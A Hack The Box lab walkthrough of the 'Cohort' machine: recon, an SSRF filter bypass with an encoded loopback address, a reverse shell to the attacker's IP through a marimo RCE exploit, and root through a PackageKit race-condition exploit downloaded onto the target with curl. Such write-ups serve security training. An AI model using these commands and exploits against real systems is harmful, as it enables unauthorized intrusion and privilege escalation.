# HTB Write-up: `Cohort`

| Field | Details |
|---|---|
| **Machine** | `Cohort` |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Release Date** | 1/8/2026 |
| **Creator** | `TheCyberGeek` |
| **Date Completed** | 13/10/2026 |
| **Author** | `Hvc45` |
| **Pwned Achievement** | [Achievement](https://labs.hackthebox.com/achievement/machine/3340269/933)

## Table of Contents

- [HTB Write-up: `Cohort`](#htb-write-up-cohort)
  - [Table of Contents](#table-of-contents)
  - [1. Summary](#1-summary)
  - [2. Reconnaissance](#2-reconnaissance)
    - [Port Scanning](#port-scanning)
    - [Host Setup](#host-setup)
  - [3. Web Enumeration](#3-web-enumeration)
  - [4. Initial Foothold](#4-initial-foothold)
    - [Update Virtual Host](#update-virtual-host)
  - [5. Privilege Escalation](#5-privilege-escalation)
  - [6. Attack Chain Overview](#6-attack-chain-overview)
  - [7. Tools \& References](#7-tools--references)
    - [Tools Used](#tools-used)
    - [References](#references)



## 1. Summary

`Cohort` is an Easy Linux machine. The web application exposes a report-source registration form vulnerable to Server-Side Request Forgery (SSRF), which is abused to reach an internal-only `/status` endpoint and disclose a hidden virtual host. The disclosed host runs a `marimo` notebook instance vulnerable to CVE-2026-39987, an unauthenticated remote code execution vulnerability, granting an initial foothold and the user flag. Privilege escalation is achieved via CVE-2026-41651, a TOCTOU race condition in PackageKit, resulting in root access.

## 2. Reconnaissance

### Port Scanning

**Full + targeted scan:**

```bash
nmap -p- -T4 --reason -oA nmap/cohort <target-host-IP>
nmap -sC -sV -p <ports> --reason -oA nmap/touch <target-host-IP>
```

**Results:**

```text
PORT     STATE SERVICE       REASON          VERSION
22/tcp  open  ssh      syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp  open  http     syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
443/tcp open  ssl/http syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
```

### Host Setup

```bash
echo "<target-host-IP>  cohort.htb" | sudo tee -a /etc/hosts
```

## 3. Web Enumeration

**Introduction page:**

> 📸 ![Cohort introduction page](img/1.png)

**Report Source URL registration page:**

> 📸 ![Report source URL registration page](img/5.png)

**Directory fuzzing:**

```bash
ffuf -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt:FUZZ \
-u https://cohort.htb/FUZZ -k -t 300 -fs 908
```

> 📸 ![Directory fuzzing results](img/6.png)

## 4. Initial Foothold

The report-source registration form includes a note stating that loopback and internal addresses are prohibited, suggesting the application may be vulnerable to SSRF. Submitting a direct loopback address such as `127.0.0.1` is rejected by the backend.

Testing payloads from PayloadsAllTheThings to bypass the filter showed that the backend uses a blacklist filter, meaning an encoded IP address such as `0x7f000001` is accepted and processed.

Abusing this behaviour to reach the internal `/status` endpoint, which is not meant to be accessed by clients, returned the result shown in the screenshot below.

> 📸 ![SSRF response disclosing /status](img/2.png)

### Update Virtual Host

```bash
echo "<target-host-IP>  nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

> 📸 ![Marimo web application](img/3.png)

The marimo version was retrieved through the same SSRF vector:

> 📸 ![Retrieved marimo version](img/4.png)

The disclosed version (0.20.4) is affected by CVE-2026-39987, an unauthenticated remote code execution vulnerability in marimo.

`https://www.exploit-db.com/exploits/52673`

```bash
python3 52673.py -u "https://nb-1be3782a8afd3ad5.cohort.htb" --lhost "10.10.14.211" --lport "8844"
```

> 📸 ![Executing the reverse shell](img/7.png)

**USER FLAG ACQUIRED**

## 5. Privilege Escalation

LinPEAS was used to enumerate the local configuration.

> 📸 ![Privilege escalation enumeration](img/8.png)

Enumeration identified PackageKit 1.2.8-2ubuntu1.2, which is vulnerable to CVE-2026-41651, a TOCTOU race condition allowing privilege escalation to root.

```bash
git clone https://github.com/0xBlackash/CVE-2026-41651
cd CVE-2026-41651
python3 -m http.server 9000
```

```bash
# From the target host
curl http://10.10.14.211:9000/CVE-2026-41651.py -o CVE-2026-41651.py
python3 CVE-2026-41651.py
```

> 📸 ![Privilege escalation execution](img/9.png)



**ROOT FLAG ACQUIRED**


## 6. Attack Chain Overview

```mermaid
flowchart
    A[Nmap Recon] --> B[Cohort Web Enum]
    B --> C[SSRF Vulnerability]
    C --> D[ /status disclosure]
    D --> E[Hidden Marimo V-Host]
    E --> F[CVE-2026-39987]
    F --> G[USER FLAG]
    F --> H[PackageKit 1.2.8-2ubuntu1.2]
    H --> I[CVE-2026-41651]
    I --> J[Privilege Escalation]
    J --> K[ROOT FLAG]
```



## 7. Tools & References

### Tools Used

- `nmap`
- `ffuf`
- `Burp Suite`
- `LinPEAS`
- `curl` / `python3 http.server`

### References

- [GTFOBins](https://gtfobins.github.io/)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [CVE-2026-39987 PoC](https://github.com/advisories/GHSA-2679-6mx9-h9xc)
- [CVE-2026-39987 Payload](https://www.exploit-db.com/exploits/52673)
- [CVE-2026-41651 PoC](https://github.com/0xBlackash/CVE-2026-41651)